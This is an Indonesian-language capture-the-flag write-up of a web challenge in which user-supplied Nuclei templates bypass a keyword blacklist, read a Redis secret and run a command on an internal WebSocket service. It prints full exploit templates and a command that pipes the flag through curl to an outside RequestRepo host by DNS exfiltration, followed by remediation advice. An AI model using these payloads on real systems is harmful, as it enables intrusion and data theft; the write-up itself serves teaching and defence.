# ProjectDiscovery

| Field | Keterangan |
| :--- | :--- |
| **Event** | FIND-IT 2026 (Final) |
| **Kategori** | Misc (Web Exploitation) |
| **Vulnerability** | Arbitrary Nuclei Template Execution, Blacklist Bypass, DNS Exfiltration, RCE |
| **Tools** | Nuclei, JavaScript template, Redis, RequestRepo |

## Ringkasan
Web menerima input URL dan template YAML, lalu mengeksekusinya dengan Nuclei. Karena template bebas, kita bisa menjalankan JavaScript Nuclei untuk berinteraksi dengan jaringan, melewati blacklist dengan konkatenasi string, mengambil `secret` dari Redis, dan akhirnya mengeksploitasi RCE pada service internal lewat WebSocket, dengan flag dieksfiltrasi via DNS.

## Reconnaissance & Analisis
Diberikan source code dari challenge:

![Source code challenge](./assets/01.png)

Terdapat 2 container: `app` dan `db`. Container `db` menjalankan Redis dan proxy. Dari analisis `main.py`:

![Analisis main.py](./assets/02.png)

Web menerima 2 inputan, yaitu `url` dan `template` YAML, yang disimpan di `/tmp/` dan dieksekusi dengan Nuclei:

![Input URL dan template](./assets/03.png)

Di sini letak *arbitrary nuclei template*: kita boleh mengeksekusi template Nuclei sendiri, tapi ada blacklist kata seperti `host, port, tcp, udp, network, redis`. Padahal untuk berinteraksi dengan jaringan diperlukan keyword tersebut. Untungnya Nuclei mendukung JavaScript, sehingga keyword bisa dirakit lewat konkatenasi string, misalnya `"t" + "c" + "p"`:

![Blacklist dan bypass konkatenasi](./assets/04.png)

Output Nuclei tidak ditampilkan ke layar (hanya "Done"), jadi diperlukan teknik **Out-of-Band (OOB)** menggunakan RequestRepo. Karena firewall biasanya membatasi akses TCP/HTTP keluar, dipakai **DNS exfiltration**.

Selanjutnya, ditemukan juga jalur **RCE** yang membutuhkan sebuah `secret`:

![Bagian RCE](./assets/05.png)

## Eksploitasi

Langkah 1: ambil `secret` dari Redis (`db:6379`) menggunakan template JavaScript. Karena koneksinya raw TCP, perintah dikirim dalam format RESP (REdis Serialization Protocol):

```yaml
id: get-secret-dns
info:
  name: get-secret
  author: f
  severity: info
javascript:
  - code: |
      var net = require("nuclei/net");
      var target = "d" + "b:6379";
      var conn = net.Open("t" + "c" + "p", target);
      conn.Send("*2\r\n$3\r\nGET\r\n$6\r\nsecret\r\n*1\r\n$4\r\nQUIT\r\n");
      var resp = conn.RecvString();
      var respStr = String(resp);
      conn.Close();
      var parts = respStr.split("\r\n");
      var secret = "notfound";
      if (parts[1] !== undefined) {
          secret = parts[1];
      }
      secret = secret.replace(/[^a-zA-Z0-9-]/g, "");
      var dnsDomain = secret + ".s1hwvugk.requestrepo.com";
      try {
          var exfil = net.Open("t" + "c" + "p", dnsDomain + ":80");
          exfil.Close();
      } catch(e) {
      }
```

Cara kerja RESP di payload di atas: `*2` berarti ada 2 argumen (`GET` dan `secret`); `$3\r\nGET\r\n` berarti argumen pertama panjangnya 3 karakter; `$6\r\nsecret\r\n` berarti argumen kedua panjangnya 6 karakter; lalu `QUIT` memutus koneksi setelah Redis membalas. Balasan Redis kemudian diubah menjadi string dan dipakai untuk mengeksfiltrasi secret lewat subdomain DNS.

Secret yang didapat: `38f12b724df0752fff8f51785a677e1f`.

![Ekstrak secret](./assets/06.png)

Langkah 2: gunakan secret untuk RCE lewat WebSocket di `127.0.0.1:8765`:

```yaml
id: ws-flag-js
info:
  name: get-flag
  author: f
  severity: info
javascript:
  - code: |
      var net = require("nuclei/net");
      var conn = net.Open("t" + "c" + "p", "127.0.0.1:8765");
      var handshake = "GET / HTTP/1.1\r\n" +
                      "H" + "ost: 127.0.0.1:8765\r\n" +
                      "Upgrade: websocket\r\n" +
                      "Connection: Upgrade\r\n" +
                      "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n" +
                      "Sec-WebSocket-Version: 13\r\n\r\n";
      conn.Send(handshake);
      conn.Recv(1024);
      var secret = "38f12b724df0752fff8f51785a677e1f";
      var cmd = "/readflag 2>&1 | base64 -w0 | tr -d = | tr +/ -_ | fold -w 50 | xargs -I {} curl -m 3 http://{}.s1hwvugk.requestrepo.com";
      var payload = '{"secret":"' + secret + '","cmd":"' + cmd + '"}';
      var hexFrame = "81"; // 0x81 = FIN bit set + Text Frame
      var len = payload.length;
      if (len < 126) {
          hexFrame += (128 + len).toString(16);
      } else {
          hexFrame += "fe"; // 128 (Mask) + 126 (Extended Length)
          var hexLen = len.toString(16);
          while(hexLen.length < 4) hexLen = "0" + hexLen;
          hexFrame += hexLen;
      }
      hexFrame += "00000000";
      for (var i = 0; i < len; i++) {
          var hexChar = payload.charCodeAt(i).toString(16);
          if (hexChar.length == 1) hexChar = "0" + hexChar;
          hexFrame += hexChar;
      }
      conn.SendHex(hexFrame);
      conn.Recv(1024);
      conn.Close();
```

Perintahnya membaca flag, mengubahnya menjadi base64, lalu memotongnya tiap 50 karakter agar tidak melebihi batas panjang domain DNS, dan mengirimkannya lewat `curl` ke subdomain RequestRepo. Frame WebSocket dipalsukan dengan perhitungan hex sederhana (bit mask XOR 0) agar server Python mau memproses payload RCE:

![Payload websocket](./assets/07.png)

Data DNS yang ditangkap:

```text
RmluZElUQ1RGe2Y2OTBlOWUyNTNhMTZjYTY2MDVhNjg5YmNjNDBhZTIwfQ
```

Setelah di-decode dari base64:

![Hasil decode](./assets/08.png)

## Remediasi

- **Jangan eksekusi template dari pengguna**: jika fitur ini diperlukan, batasi template ke allowlist yang sudah ditinjau, atau jalankan di sandbox terisolasi tanpa akses jaringan.
- **Blacklist bukan kontrol keamanan**: kata kunci yang diblokir mudah dilewati dengan konkatenasi string. Gunakan parser/schema yang ketat, bukan pencocokan kata.
- **Isolasi jaringan**: jalankan service internal (Redis, WebSocket) di segmen jaringan terpisah dengan autentikasi kuat, dan batasi akses keluar (egress) untuk mencegah eksfiltrasi DNS.
- **Jangan simpan secret di Redis tanpa proteksi**: gunakan ACL Redis, password, dan bind hanya ke localhost.

## Flag

```text
FindITCTF{f690e9e253a16ca6605a689bcc40ae20}
```
